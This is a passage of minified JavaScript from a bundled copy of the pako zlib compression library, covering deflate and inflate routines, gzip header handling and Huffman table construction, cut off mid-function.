o.Buf16(2*O),this.dyn_dtree=new o.Buf16(2*(2*C+1)),this.bl_tree=new o.Buf16(2*(2*R+1)),ie(this.dyn_ltree),ie(this.dyn_dtree),ie(this.bl_tree),this.l_desc=null,this.d_desc=null,this.bl_desc=null,this.bl_count=new o.Buf16(j+1),this.heap=new o.Buf16(2*z+1),ie(this.heap),this.heap_len=0,this.heap_max=0,this.depth=new o.Buf16(2*z+1),ie(this.depth),this.l_buf=0,this.lit_bufsize=0,this.last_lit=0,this.d_buf=0,this.opt_len=0,this.static_len=0,this.matches=0,this.insert=0,this.bi_buf=0,this.bi_valid=0}function de(g){var D;return g&&g.state?(g.total_in=g.total_out=0,g.data_type=b,(D=g.state).pending=0,D.pending_out=0,D.wrap<0&&(D.wrap=-D.wrap),D.status=D.wrap?E:$,g.adler=D.wrap===2?0:1,D.last_flush=c,n._tr_init(D),v):U(g,m)}function Ee(g){var D=de(g);return D===v&&(function(F){F.window_size=2*F.w_size,ie(F.head),F.max_lazy_match=a[F.level].max_lazy,F.good_match=a[F.level].good_length,F.nice_match=a[F.level].nice_length,F.max_chain_length=a[F.level].max_chain,F.strstart=0,F.block_start=0,F.lookahead=0,F.insert=0,F.match_length=F.prev_length=P-1,F.match_available=0,F.ins_h=0})(g.state),D}function Ae(g,D,F,S,_,T){if(!g)return m;var W=1;if(D===f&&(D=6),S<0?(W=0,S=-S):15<S&&(W=2,S-=16),_<1||x<_||F!==k||S<8||15<S||D<0||9<D||T<0||y<T)return U(g,m);S===8&&(S=9);var Z=new re;return(g.state=Z).strm=g,Z.wrap=W,Z.gzhead=null,Z.w_bits=S,Z.w_size=1<<Z.w_bits,Z.w_mask=Z.w_size-1,Z.hash_bits=_+7,Z.hash_size=1<<Z.hash_bits,Z.hash_mask=Z.hash_size-1,Z.hash_shift=~~((Z.hash_bits+P-1)/P),Z.window=new o.Buf8(2*Z.w_size),Z.head=new o.Buf16(Z.hash_size),Z.prev=new o.Buf16(Z.w_size),Z.lit_bufsize=1<<_+6,Z.pending_buf_size=4*Z.lit_bufsize,Z.pending_buf=new o.Buf8(Z.pending_buf_size),Z.d_buf=1*Z.lit_bufsize,Z.l_buf=3*Z.lit_bufsize,Z.level=D,Z.strategy=T,Z.method=F,Ee(g)}a=[new oe(0,0,0,0,function(g,D){var F=65535;for(F>g.pending_buf_size-5&&(F=g.pending_buf_size-5);;){if(g.lookahead<=1){if(ve(g),g.lookahead===0&&D===c)return d;if(g.lookahead===0)break}g.strstart+=g.lookahead,g.lookahead=0;var S=g.block_start+F;if((g.strstart===0||g.strstart>=S)&&(g.lookahead=g.strstart-S,g.strstart=S,L(g,!1),g.strm.avail_out===0)||g.strstart-g.block_start>=g.w_size-K&&(L(g,!1),g.strm.avail_out===0))return d}return g.insert=0,D===p?(L(g,!0),g.strm.avail_out===0?J:N):(g.strstart>g.block_start&&(L(g,!1),g.strm.avail_out),d)}),new oe(4,4,8,4,se),new oe(4,5,16,8,se),new oe(4,6,32,32,se),new oe(4,4,16,16,le),new oe(8,16,32,32,le),new oe(8,16,128,128,le),new oe(8,32,128,256,le),new oe(32,128,258,1024,le),new oe(32,258,258,4096,le)],s.deflateInit=function(g,D){return Ae(g,D,k,15,8,0)},s.deflateInit2=Ae,s.deflateReset=Ee,s.deflateResetKeep=de,s.deflateSetHeader=function(g,D){return g&&g.state?g.state.wrap!==2?m:(g.state.gzhead=D,v):m},s.deflate=function(g,D){var F,S,_,T;if(!g||!g.state||5<D||D<0)return g?U(g,m):m;if(S=g.state,!g.output||!g.input&&g.avail_in!==0||S.status===666&&D!==p)return U(g,g.avail_out===0?-5:m);if(S.strm=g,F=S.last_flush,S.last_flush=D,S.status===E)if(S.wrap===2)g.adler=0,te(S,31),te(S,139),te(S,8),S.gzhead?(te(S,(S.gzhead.text?1:0)+(S.gzhead.hcrc?2:0)+(S.gzhead.extra?4:0)+(S.gzhead.name?8:0)+(S.gzhead.comment?16:0)),te(S,255&S.gzhead.time),te(S,S.gzhead.time>>8&255),te(S,S.gzhead.time>>16&255),te(S,S.gzhead.time>>24&255),te(S,S.level===9?2:2<=S.strategy||S.level<2?4:0),te(S,255&S.gzhead.os),S.gzhead.extra&&S.gzhead.extra.length&&(te(S,255&S.gzhead.extra.length),te(S,S.gzhead.extra.length>>8&255)),S.gzhead.hcrc&&(g.adler=u(g.adler,S.pending_buf,S.pending,0)),S.gzindex=0,S.status=69):(te(S,0),te(S,0),te(S,0),te(S,0),te(S,0),te(S,S.level===9?2:2<=S.strategy||S.level<2?4:0),te(S,3),S.status=$);else{var W=k+(S.w_bits-8<<4)<<8;W|=(2<=S.strategy||S.level<2?0:S.level<6?1:S.level===6?2:3)<<6,S.strstart!==0&&(W|=32),W+=31-W%31,S.status=$,Y(S,W),S.strstart!==0&&(Y(S,g.adler>>>16),Y(S,65535&g.adler)),g.adler=1}if(S.status===69)if(S.gzhead.extra){for(_=S.pending;S.gzindex<(65535&S.gzhead.extra.length)&&(S.pending!==S.pending_buf_size||(S.gzhead.hcrc&&S.pending>_&&(g.adler=u(g.adler,S.pending_buf,S.pending-_,_)),A(g),_=S.pending,S.pending!==S.pending_buf_size));)te(S,255&S.gzhead.extra[S.gzindex]),S.gzindex++;S.gzhead.hcrc&&S.pending>_&&(g.adler=u(g.adler,S.pending_buf,S.pending-_,_)),S.gzindex===S.gzhead.extra.length&&(S.gzindex=0,S.status=73)}else S.status=73;if(S.status===73)if(S.gzhead.name){_=S.pending;do{if(S.pending===S.pending_buf_size&&(S.gzhead.hcrc&&S.pending>_&&(g.adler=u(g.adler,S.pending_buf,S.pending-_,_)),A(g),_=S.pending,S.pending===S.pending_buf_size)){T=1;break}T=S.gzindex<S.gzhead.name.length?255&S.gzhead.name.charCodeAt(S.gzindex++):0,te(S,T)}while(T!==0);S.gzhead.hcrc&&S.pending>_&&(g.adler=u(g.adler,S.pending_buf,S.pending-_,_)),T===0&&(S.gzindex=0,S.status=91)}else S.status=91;if(S.status===91)if(S.gzhead.comment){_=S.pending;do{if(S.pending===S.pending_buf_size&&(S.gzhead.hcrc&&S.pending>_&&(g.adler=u(g.adler,S.pending_buf,S.pending-_,_)),A(g),_=S.pending,S.pending===S.pending_buf_size)){T=1;break}T=S.gzindex<S.gzhead.comment.length?255&S.gzhead.comment.charCodeAt(S.gzindex++):0,te(S,T)}while(T!==0);S.gzhead.hcrc&&S.pending>_&&(g.adler=u(g.adler,S.pending_buf,S.pending-_,_)),T===0&&(S.status=103)}else S.status=103;if(S.status===103&&(S.gzhead.hcrc?(S.pending+2>S.pending_buf_size&&A(g),S.pending+2<=S.pending_buf_size&&(te(S,255&g.adler),te(S,g.adler>>8&255),g.adler=0,S.status=$)):S.status=$),S.pending!==0){if(A(g),g.avail_out===0)return S.last_flush=-1,v}else if(g.avail_in===0&&q(D)<=q(F)&&D!==p)return U(g,-5);if(S.status===666&&g.avail_in!==0)return U(g,-5);if(g.avail_in!==0||S.lookahead!==0||D!==c&&S.status!==666){var Z=S.strategy===2?(function(M,V){for(var ee;;){if(M.lookahead===0&&(ve(M),M.lookahead===0)){if(V===c)return d;break}if(M.match_length=0,ee=n._tr_tally(M,0,M.window[M.strstart]),M.lookahead--,M.strstart++,ee&&(L(M,!1),M.strm.avail_out===0))return d}return M.insert=0,V===p?(L(M,!0),M.strm.avail_out===0?J:N):M.last_lit&&(L(M,!1),M.strm.avail_out===0)?d:B})(S,D):S.strategy===3?(function(M,V){for(var ee,G,ae,he,ue=M.window;;){if(M.lookahead<=H){if(ve(M),M.lookahead<=H&&V===c)return d;if(M.lookahead===0)break}if(M.match_length=0,M.lookahead>=P&&0<M.strstart&&(G=ue[ae=M.strstart-1])===ue[++ae]&&G===ue[++ae]&&G===ue[++ae]){he=M.strstart+H;do;while(G===ue[++ae]&&G===ue[++ae]&&G===ue[++ae]&&G===ue[++ae]&&G===ue[++ae]&&G===ue[++ae]&&G===ue[++ae]&&G===ue[++ae]&&ae<he);M.match_length=H-(he-ae),M.match_length>M.lookahead&&(M.match_length=M.lookahead)}if(M.match_length>=P?(ee=n._tr_tally(M,1,M.match_length-P),M.lookahead-=M.match_length,M.strstart+=M.match_length,M.match_length=0):(ee=n._tr_tally(M,0,M.window[M.strstart]),M.lookahead--,M.strstart++),ee&&(L(M,!1),M.strm.avail_out===0))return d}return M.insert=0,V===p?(L(M,!0),M.strm.avail_out===0?J:N):M.last_lit&&(L(M,!1),M.strm.avail_out===0)?d:B})(S,D):a[S.level].func(S,D);if(Z!==J&&Z!==N||(S.status=666),Z===d||Z===J)return g.avail_out===0&&(S.last_flush=-1),v;if(Z===B&&(D===1?n._tr_align(S):D!==5&&(n._tr_stored_block(S,0,0,!1),D===3&&(ie(S.head),S.lookahead===0&&(S.strstart=0,S.block_start=0,S.insert=0))),A(g),g.avail_out===0))return S.last_flush=-1,v}return D!==p?v:S.wrap<=0?1:(S.wrap===2?(te(S,255&g.adler),te(S,g.adler>>8&255),te(S,g.adler>>16&255),te(S,g.adler>>24&255),te(S,255&g.total_in),te(S,g.total_in>>8&255),te(S,g.total_in>>16&255),te(S,g.total_in>>24&255)):(Y(S,g.adler>>>16),Y(S,65535&g.adler)),A(g),0<S.wrap&&(S.wrap=-S.wrap),S.pending!==0?v:1)},s.deflateEnd=function(g){var D;return g&&g.state?(D=g.state.status)!==E&&D!==69&&D!==73&&D!==91&&D!==103&&D!==$&&D!==666?U(g,m):(g.state=null,D===$?U(g,-3):v):m},s.deflateSetDictionary=function(g,D){var F,S,_,T,W,Z,M,V,ee=D.length;if(!g||!g.state||(T=(F=g.state).wrap)===2||T===1&&F.status!==E||F.lookahead)return m;for(T===1&&(g.adler=l(g.adler,D,ee,0)),F.wrap=0,ee>=F.w_size&&(T===0&&(ie(F.head),F.strstart=0,F.block_start=0,F.insert=0),V=new o.Buf8(F.w_size),o.arraySet(V,D,ee-F.w_size,F.w_size,0),D=V,ee=F.w_size),W=g.avail_in,Z=g.next_in,M=g.input,g.avail_in=ee,g.next_in=0,g.input=D,ve(F);F.lookahead>=P;){for(S=F.strstart,_=F.lookahead-(P-1);F.ins_h=(F.ins_h<<F.hash_shift^F.window[S+P-1])&F.hash_mask,F.prev[S&F.w_mask]=F.head[F.ins_h],F.head[F.ins_h]=S,S++,--_;);F.strstart=S,F.lookahead=P-1,ve(F)}return F.strstart+=F.lookahead,F.block_start=F.strstart,F.insert=F.lookahead,F.lookahead=0,F.match_length=F.prev_length=P-1,F.match_available=0,g.next_in=Z,g.input=M,g.avail_in=W,F.wrap=T,v},s.deflateInfo="pako deflate (from Nodeca project)"},{"../utils/common":41,"./adler32":43,"./crc32":45,"./messages":51,"./trees":52}],47:[function(i,r,s){r.exports=function(){this.text=0,this.time=0,this.xflags=0,this.os=0,this.extra=null,this.extra_len=0,this.name="",this.comment="",this.hcrc=0,this.done=!1}},{}],48:[function(i,r,s){r.exports=function(a,o){var n,l,u,h,c,p,v,m,f,y,b,k,x,z,C,R,O,j,P,H,K,E,$,d,B;n=a.state,l=a.next_in,d=a.input,u=l+(a.avail_in-5),h=a.next_out,B=a.output,c=h-(o-a.avail_out),p=h+(a.avail_out-257),v=n.dmax,m=n.wsize,f=n.whave,y=n.wnext,b=n.window,k=n.hold,x=n.bits,z=n.lencode,C=n.distcode,R=(1<<n.lenbits)-1,O=(1<<n.distbits)-1;e:do{x<15&&(k+=d[l++]<<x,x+=8,k+=d[l++]<<x,x+=8),j=z[k&R];t:for(;;){if(k>>>=P=j>>>24,x-=P,(P=j>>>16&255)===0)B[h++]=65535&j;else{if(!(16&P)){if((64&P)==0){j=z[(65535&j)+(k&(1<<P)-1)];continue t}if(32&P){n.mode=12;break e}a.msg="invalid literal/length code",n.mode=30;break e}H=65535&j,(P&=15)&&(x<P&&(k+=d[l++]<<x,x+=8),H+=k&(1<<P)-1,k>>>=P,x-=P),x<15&&(k+=d[l++]<<x,x+=8,k+=d[l++]<<x,x+=8),j=C[k&O];i:for(;;){if(k>>>=P=j>>>24,x-=P,!(16&(P=j>>>16&255))){if((64&P)==0){j=C[(65535&j)+(k&(1<<P)-1)];continue i}a.msg="invalid distance code",n.mode=30;break e}if(K=65535&j,x<(P&=15)&&(k+=d[l++]<<x,(x+=8)<P&&(k+=d[l++]<<x,x+=8)),v<(K+=k&(1<<P)-1)){a.msg="invalid distance too far back",n.mode=30;break e}if(k>>>=P,x-=P,(P=h-c)<K){if(f<(P=K-P)&&n.sane){a.msg="invalid distance too far back",n.mode=30;break e}if($=b,(E=0)===y){if(E+=m-P,P<H){for(H-=P;B[h++]=b[E++],--P;);E=h-K,$=B}}else if(y<P){if(E+=m+y-P,(P-=y)<H){for(H-=P;B[h++]=b[E++],--P;);if(E=0,y<H){for(H-=P=y;B[h++]=b[E++],--P;);E=h-K,$=B}}}else if(E+=y-P,P<H){for(H-=P;B[h++]=b[E++],--P;);E=h-K,$=B}for(;2<H;)B[h++]=$[E++],B[h++]=$[E++],B[h++]=$[E++],H-=3;H&&(B[h++]=$[E++],1<H&&(B[h++]=$[E++]))}else{for(E=h-K;B[h++]=B[E++],B[h++]=B[E++],B[h++]=B[E++],2<(H-=3););H&&(B[h++]=B[E++],1<H&&(B[h++]=B[E++]))}break}}break}}while(l<u&&h<p);l-=H=x>>3,k&=(1<<(x-=H<<3))-1,a.next_in=l,a.next_out=h,a.avail_in=l<u?u-l+5:5-(l-u),a.avail_out=h<p?p-h+257:257-(h-p),n.hold=k,n.bits=x}},{}],49:[function(i,r,s){var a=i("../utils/common"),o=i("./adler32"),n=i("./crc32"),l=i("./inffast"),u=i("./inftrees"),h=1,c=2,p=0,v=-2,m=1,f=852,y=592;function b(E){return(E>>>24&255)+(E>>>8&65280)+((65280&E)<<8)+((255&E)<<24)}function k(){this.mode=0,this.last=!1,this.wrap=0,this.havedict=!1,this.flags=0,this.dmax=0,this.check=0,this.total=0,this.head=null,this.wbits=0,this.wsize=0,this.whave=0,this.wnext=0,this.window=null,this.hold=0,this.bits=0,this.length=0,this.offset=0,this.extra=0,this.lencode=null,this.distcode=null,this.lenbits=0,this.distbits=0,this.ncode=0,this.nlen=0,this.ndist=0,this.have=0,this.next=null,this.lens=new a.Buf16(320),this.work=new a.Buf16(288),this.lendyn=null,this.distdyn=null,this.sane=0,this.back=0,this.was=0}function x(E){var $;return E&&E.state?($=E.state,E.total_in=E.total_out=$.total=0,E.msg="",$.wrap&&(E.adler=1&$.wrap),$.mode=m,$.last=0,$.havedict=0,$.dmax=32768,$.head=null,$.hold=0,$.bits=0,$.lencode=$.lendyn=new a.Buf32(f),$.distcode=$.distdyn=new a.Buf32(y),$.sane=1,$.back=-1,p):v}function z(E){var $;return E&&E.state?(($=E.state).wsize=0,$.whave=0,$.wnext=0,x(E)):v}function C(E,$){var d,B;return E&&E.state?(B=E.state,$<0?(d=0,$=-$):(d=1+($>>4),$<48&&($&=15)),$&&($<8||15<$)?v:(B.window!==null&&B.wbits!==$&&(B.window=null),B.wrap=d,B.wbits=$,z(E))):v}function R(E,$){var d,B;return E?(B=new k,(E.state=B).window=null,(d=C(E,$))!==p&&(E.state=null),d):v}var O,j,P=!0;function H(E){if(P){var $;for(O=new a.Buf32(512),j=new a.Buf32(32),$=0;$<144;)E.lens[$++]=8;for(;$<256;)E.lens[$++]=9;for(;$<280;)E.lens[$++]=7;for(;$<288;)E.lens[$++]=8;for(u(h,E.lens,0,288,O,0,E.work,{bits:9}),$=0;$<32;)E.lens[$++]=5;u(c,E.lens,0,32,j,0,E.work,{bits:5}),P=!1}E.lencode=O,E.lenbits=9,E.distcode=j,E.distbits=5}function K(E,$,d,B){var J,N=E.state;return N.window===null&&(N.wsize=1<<N.wbits,N.wnext=0,N.whave=0,N.window=new a.Buf8(N.wsize)),B>=N.wsize?(a.arraySet(N.window,$,d-N.wsize,N.wsize,0),N.wnext=0,N.whave=N.wsize):(B<(J=N.wsize-N.wnext)&&(J=B),a.arraySet(N.window,$,d-B,J,N.wnext),(B-=J)?(a.arraySet(N.window,$,d-B,B,0),N.wnext=B,N.whave=N.wsize):(N.wnext+=J,N.wnext===N.wsize&&(N.wnext=0),N.whave<N.wsize&&(N.whave+=J))),0}s.inflateReset=z,s.inflateReset2=C,s.inflateResetKeep=x,s.inflateInit=function(E){return R(E,15)},s.inflateInit2=R,s.inflate=function(E,$){var d,B,J,N,U,q,ie,A,L,te,Y,X,ve,se,le,oe,re,de,Ee,Ae,g,D,F,S,_=0,T=new a.Buf8(4),W=[16,17,18,0,8,7,9,6,10,5,11,4,12,3,13,2,14,1,15];if(!E||!E.state||!E.output||!E.input&&E.avail_in!==0)return v;(d=E.state).mode===12&&(d.mode=13),U=E.next_out,J=E.output,ie=E.avail_out,N=E.next_in,B=E.input,q=E.avail_in,A=d.hold,L=d.bits,te=q,Y=ie,D=p;e:for(;;)switch(d.mode){case m:if(d.wrap===0){d.mode=13;break}for(;L<16;){if(q===0)break e;q--,A+=B[N++]<<L,L+=8}if(2&d.wrap&&A===35615){T[d.check=0]=255&A,T[1]=A>>>8&255,d.check=n(d.check,T,2,0),L=A=0,d.mode=2;break}if(d.flags=0,d.head&&(d.head.done=!1),!(1&d.wrap)||(((255&A)<<8)+(A>>8))%31){E.msg="incorrect header check",d.mode=30;break}if((15&A)!=8){E.msg="unknown compression method",d.mode=30;break}if(L-=4,g=8+(15&(A>>>=4)),d.wbits===0)d.wbits=g;else if(g>d.wbits){E.msg="invalid window size",d.mode=30;break}d.dmax=1<<g,E.adler=d.check=1,d.mode=512&A?10:12,L=A=0;break;case 2:for(;L<16;){if(q===0)break e;q--,A+=B[N++]<<L,L+=8}if(d.flags=A,(255&d.flags)!=8){E.msg="unknown compression method",d.mode=30;break}if(57344&d.flags){E.msg="unknown header flags set",d.mode=30;break}d.head&&(d.head.text=A>>8&1),512&d.flags&&(T[0]=255&A,T[1]=A>>>8&255,d.check=n(d.check,T,2,0)),L=A=0,d.mode=3;case 3:for(;L<32;){if(q===0)break e;q--,A+=B[N++]<<L,L+=8}d.head&&(d.head.time=A),512&d.flags&&(T[0]=255&A,T[1]=A>>>8&255,T[2]=A>>>16&255,T[3]=A>>>24&255,d.check=n(d.check,T,4,0)),L=A=0,d.mode=4;case 4:for(;L<16;){if(q===0)break e;q--,A+=B[N++]<<L,L+=8}d.head&&(d.head.xflags=255&A,d.head.os=A>>8),512&d.flags&&(T[0]=255&A,T[1]=A>>>8&255,d.check=n(d.check,T,2,0)),L=A=0,d.mode=5;case 5:if(1024&d.flags){for(;L<16;){if(q===0)break e;q--,A+=B[N++]<<L,L+=8}d.length=A,d.head&&(d.head.extra_len=A),512&d.flags&&(T[0]=255&A,T[1]=A>>>8&255,d.check=n(d.check,T,2,0)),L=A=0}else d.head&&(d.head.extra=null);d.mode=6;case 6:if(1024&d.flags&&(q<(X=d.length)&&(X=q),X&&(d.head&&(g=d.head.extra_len-d.length,d.head.extra||(d.head.extra=new Array(d.head.extra_len)),a.arraySet(d.head.extra,B,N,X,g)),512&d.flags&&(d.check=n(d.check,B,X,N)),q-=X,N+=X,d.length-=X),d.length))break e;d.length=0,d.mode=7;case 7:if(2048&d.flags){if(q===0)break e;for(X=0;g=B[N+X++],d.head&&g&&d.length<65536&&(d.head.name+=String.fromCharCode(g)),g&&X<q;);if(512&d.flags&&(d.check=n(d.check,B,X,N)),q-=X,N+=X,g)break e}else d.head&&(d.head.name=null);d.length=0,d.mode=8;case 8:if(4096&d.flags){if(q===0)break e;for(X=0;g=B[N+X++],d.head&&g&&d.length<65536&&(d.head.comment+=String.fromCharCode(g)),g&&X<q;);if(512&d.flags&&(d.check=n(d.check,B,X,N)),q-=X,N+=X,g)break e}else d.head&&(d.head.comment=null);d.mode=9;case 9:if(512&d.flags){for(;L<16;){if(q===0)break e;q--,A+=B[N++]<<L,L+=8}if(A!==(65535&d.check)){E.msg="header crc mismatch",d.mode=30;break}L=A=0}d.head&&(d.head.hcrc=d.flags>>9&1,d.head.done=!0),E.adler=d.check=0,d.mode=12;break;case 10:for(;L<32;){if(q===0)break e;q--,A+=B[N++]<<L,L+=8}E.adler=d.check=b(A),L=A=0,d.mode=11;case 11:if(d.havedict===0)return E.next_out=U,E.avail_out=ie,E.next_in=N,E.avail_in=q,d.hold=A,d.bits=L,2;E.adler=d.check=1,d.mode=12;case 12:if($===5||$===6)break e;case 13:if(d.last){A>>>=7&L,L-=7&L,d.mode=27;break}for(;L<3;){if(q===0)break e;q--,A+=B[N++]<<L,L+=8}switch(d.last=1&A,L-=1,3&(A>>>=1)){case 0:d.mode=14;break;case 1:if(H(d),d.mode=20,$!==6)break;A>>>=2,L-=2;break e;case 2:d.mode=17;break;case 3:E.msg="invalid block type",d.mode=30}A>>>=2,L-=2;break;case 14:for(A>>>=7&L,L-=7&L;L<32;){if(q===0)break e;q--,A+=B[N++]<<L,L+=8}if((65535&A)!=(A>>>16^65535)){E.msg="invalid stored block lengths",d.mode=30;break}if(d.length=65535&A,L=A=0,d.mode=15,$===6)break e;case 15:d.mode=16;case 16:if(X=d.length){if(q<X&&(X=q),ie<X&&(X=ie),X===0)break e;a.arraySet(J,B,N,X,U),q-=X,N+=X,ie-=X,U+=X,d.length-=X;break}d.mode=12;break;case 17:for(;L<14;){if(q===0)break e;q--,A+=B[N++]<<L,L+=8}if(d.nlen=257+(31&A),A>>>=5,L-=5,d.ndist=1+(31&A),A>>>=5,L-=5,d.ncode=4+(15&A),A>>>=4,L-=4,286<d.nlen||30<d.ndist){E.msg="too many length or distance symbols",d.mode=30;break}d.have=0,d.mode=18;case 18:for(;d.have<d.ncode;){for(;L<3;){if(q===0)break e;q--,A+=B[N++]<<L,L+=8}d.lens[W[d.have++]]=7&A,A>>>=3,L-=3}for(;d.have<19;)d.lens[W[d.have++]]=0;if(d.lencode=d.lendyn,d.lenbits=7,F={bits:d.lenbits},D=u(0,d.lens,0,19,d.lencode,0,d.work,F),d.lenbits=F.bits,D){E.msg="invalid code lengths set",d.mode=30;break}d.have=0,d.mode=19;case 19:for(;d.have<d.nlen+d.ndist;){for(;oe=(_=d.lencode[A&(1<<d.lenbits)-1])>>>16&255,re=65535&_,!((le=_>>>24)<=L);){if(q===0)break e;q--,A+=B[N++]<<L,L+=8}if(re<16)A>>>=le,L-=le,d.lens[d.have++]=re;else{if(re===16){for(S=le+2;L<S;){if(q===0)break e;q--,A+=B[N++]<<L,L+=8}if(A>>>=le,L-=le,d.have===0){E.msg="invalid bit length repeat",d.mode=30;break}g=d.lens[d.have-1],X=3+(3&A),A>>>=2,L-=2}else if(re===17){for(S=le+3;L<S;){if(q===0)break e;q--,A+=B[N++]<<L,L+=8}L-=le,g=0,X=3+(7&(A>>>=le)),A>>>=3,L-=3}else{for(S=le+7;L<S;){if(q===0)break e;q--,A+=B[N++]<<L,L+=8}L-=le,g=0,X=11+(127&(A>>>=le)),A>>>=7,L-=7}if(d.have+X>d.nlen+d.ndist){E.msg="invalid bit length repeat",d.mode=30;break}for(;X--;)d.lens[d.have++]=g}}if(d.mode===30)break;if(d.lens[256]===0){E.msg="invalid code -- missing end-of-block",d.mode=30;break}if(d.lenbits=9,F={bits:d.lenbits},D=u(h,d.lens,0,d.nlen,d.lencode,0,d.work,F),d.lenbits=F.bits,D){E.msg="invalid literal/lengths set",d.mode=30;break}if(d.distbits=6,d.distcode=d.distdyn,F={bits:d.distbits},D=u(c,d.lens,d.nlen,d.ndist,d.distcode,0,d.work,F),d.distbits=F.bits,D){E.msg="invalid distances set",d.mode=30;break}if(d.mode=20,$===6)break e;case 20:d.mode=21;case 21:if(6<=q&&258<=ie){E.next_out=U,E.avail_out=ie,E.next_in=N,E.avail_in=q,d.hold=A,d.bits=L,l(E,Y),U=E.next_out,J=E.output,ie=E.avail_out,N=E.next_in,B=E.input,q=E.avail_in,A=d.hold,L=d.bits,d.mode===12&&(d.back=-1);break}for(d.back=0;oe=(_=d.lencode[A&(1<<d.lenbits)-1])>>>16&255,re=65535&_,!((le=_>>>24)<=L);){if(q===0)break e;q--,A+=B[N++]<<L,L+=8}if(oe&&(240&oe)==0){for(de=le,Ee=oe,Ae=re;oe=(_=d.lencode[Ae+((A&(1<<de+Ee)-1)>>de)])>>>16&255,re=65535&_,!(de+(le=_>>>24)<=L);){if(q===0)break e;q--,A+=B[N++]<<L,L+=8}A>>>=de,L-=de,d.back+=de}if(A>>>=le,L-=le,d.back+=le,d.length=re,oe===0){d.mode=26;break}if(32&oe){d.back=-1,d.mode=12;break}if(64&oe){E.msg="invalid literal/length code",d.mode=30;break}d.extra=15&oe,d.mode=22;case 22:if(d.extra){for(S=d.extra;L<S;){if(q===0)break e;q--,A+=B[N++]<<L,L+=8}d.length+=A&(1<<d.extra)-1,A>>>=d.extra,L-=d.extra,d.back+=d.extra}d.was=d.length,d.mode=23;case 23:for(;oe=(_=d.distcode[A&(1<<d.distbits)-1])>>>16&255,re=65535&_,!((le=_>>>24)<=L);){if(q===0)break e;q--,A+=B[N++]<<L,L+=8}if((240&oe)==0){for(de=le,Ee=oe,Ae=re;oe=(_=d.distcode[Ae+((A&(1<<de+Ee)-1)>>de)])>>>16&255,re=65535&_,!(de+(le=_>>>24)<=L);){if(q===0)break e;q--,A+=B[N++]<<L,L+=8}A>>>=de,L-=de,d.back+=de}if(A>>>=le,L-=le,d.back+=le,64&oe){E.msg="invalid distance code",d.mode=30;break}d.offset=re,d.extra=15&oe,d.mode=24;case 24:if(d.extra){for(S=d.extra;L<S;){if(q===0)break e;q--,A+=B[N++]<<L,L+=8}d.offset+=A&(1<<d.extra)-1,A>>>=d.extra,L-=d.extra,d.back+=d.extra}if(d.offset>d.dmax){E.msg="invalid distance too far back",d.mode=30;break}d.mode=25;case 25:if(ie===0)break e;if(X=Y-ie,d.offset>X){if((X=d.offset-X)>d.whave&&d.sane){E.msg="invalid distance too far back",d.mode=30;break}ve=X>d.wnext?(X-=d.wnext,d.wsize-X):d.wnext-X,X>d.length&&(X=d.length),se=d.window}else se=J,ve=U-d.offset,X=d.length;for(ie<X&&(X=ie),ie-=X,d.length-=X;J[U++]=se[ve++],--X;);d.length===0&&(d.mode=21);break;case 26:if(ie===0)break e;J[U++]=d.length,ie--,d.mode=21;break;case 27:if(d.wrap){for(;L<32;){if(q===0)break e;q--,A|=B[N++]<<L,L+=8}if(Y-=ie,E.total_out+=Y,d.total+=Y,Y&&(E.adler=d.check=d.flags?n(d.check,J,Y,U-Y):o(d.check,J,Y,U-Y)),Y=ie,(d.flags?A:b(A))!==d.check){E.msg="incorrect data check",d.mode=30;break}L=A=0}d.mode=28;case 28:if(d.wrap&&d.flags){for(;L<32;){if(q===0)break e;q--,A+=B[N++]<<L,L+=8}if(A!==(4294967295&d.total)){E.msg="incorrect length check",d.mode=30;break}L=A=0}d.mode=29;case 29:D=1;break e;case 30:D=-3;break e;case 31:return-4;case 32:default:return v}return E.next_out=U,E.avail_out=ie,E.next_in=N,E.avail_in=q,d.hold=A,d.bits=L,(d.wsize||Y!==E.avail_out&&d.mode<30&&(d.mode<27||$!==4))&&K(E,E.output,E.next_out,Y-E.avail_out)?(d.mode=31,-4):(te-=E.avail_in,Y-=E.avail_out,E.total_in+=te,E.total_out+=Y,d.total+=Y,d.wrap&&Y&&(E.adler=d.check=d.flags?n(d.check,J,Y,E.next_out-Y):o(d.check,J,Y,E.next_out-Y)),E.data_type=d.bits+(d.last?64:0)+(d.mode===12?128:0)+(d.mode===20||d.mode===15?256:0),(te==0&&Y===0||$===4)&&D===p&&(D=-5),D)},s.inflateEnd=function(E){if(!E||!E.state)return v;var $=E.state;return $.window&&($.window=null),E.state=null,p},s.inflateGetHeader=function(E,$){var d;return E&&E.state?(2&(d=E.state).wrap)==0?v:((d.head=$).done=!1,p):v},s.inflateSetDictionary=function(E,$){var d,B=$.length;return E&&E.state?(d=E.state).wrap!==0&&d.mode!==11?v:d.mode===11&&o(1,$,B,0)!==d.check?-3:K(E,$,B,B)?(d.mode=31,-4):(d.havedict=1,p):v},s.inflateInfo="pako inflate (from Nodeca project)"},{"../utils/common":41,"./adler32":43,"./crc32":45,"./inffast":48,"./inftrees":50}],50:[function(i,r,s){var a=i("../utils/common"),o=[3,4,5,6,7,8,9,10,11,13,15,17,19,23,27,31,35,43,51,59,67,83,99,115,131,163,195,227,258,0,0],n=[16,16,16,16,16,16,16,16,17,17,17,17,18,18,18,18,19,19,19,19,20,20,20,20,21,21,21,21,16,72,78],l=[1,2,3,4,5,7,9,13,17,25,33,49,65,97,129,193,257,385,513,769,1025,1537,2049,3073,4097,6145,8193,12289,16385,24577,0,0],u=[16,16,16,16,17,17,18,18,19,19,20,20,21,21,22,22,23,23,24,24,25,25,26,26,27,27,28,28,29,29,64,64];r.exports=function(h,c,p,v,m,f,y,b){var k,x,z,C,R,O,j,P,H,K=b.bits,E=0,$=0,d=0,B=0,J=0,N=0,U=0,q=0,ie=0,A=0,L=null,te=0,Y=new a.Buf16(16),X=new a.Buf16(16),ve=null,se=0;for(E=0;E<=15;E++)Y[E]=0;for($=0;$<v;$++)Y[c[p+$]]++;for(J=K,B=15;1<=B&&Y[B]===0;B--);if(B<J&&(J=B),B===0)return m[f++]=20971520,m[f++]=20971520,b.bits=1,0;for(d=1;d<B&&Y[d]===0;d++);for(J<d&&(J=d),E=q=1;E<=15;E++)if(q<<=1,(q-=Y[E])<0)return-1;if(0<q&&(h===0||B!==1))return-1;for(X[1]=0,E=1;E<15;E++)X[E+1]=X[E]+Y[E];for($=0;$<v;$++)c[p+$]!==0&&(y[X[c[p+$]]++]=$);if(O=h===0?(L=ve=y,19):h===1?(L=o,te-=257,ve=n,se-=257,256):(L=l,ve=u,-1),E=d,R=f,U=$=A=0,z=-1,C=(ie=1<<(N=J))-1,h===1&&852<ie||h===2&&592<ie)return 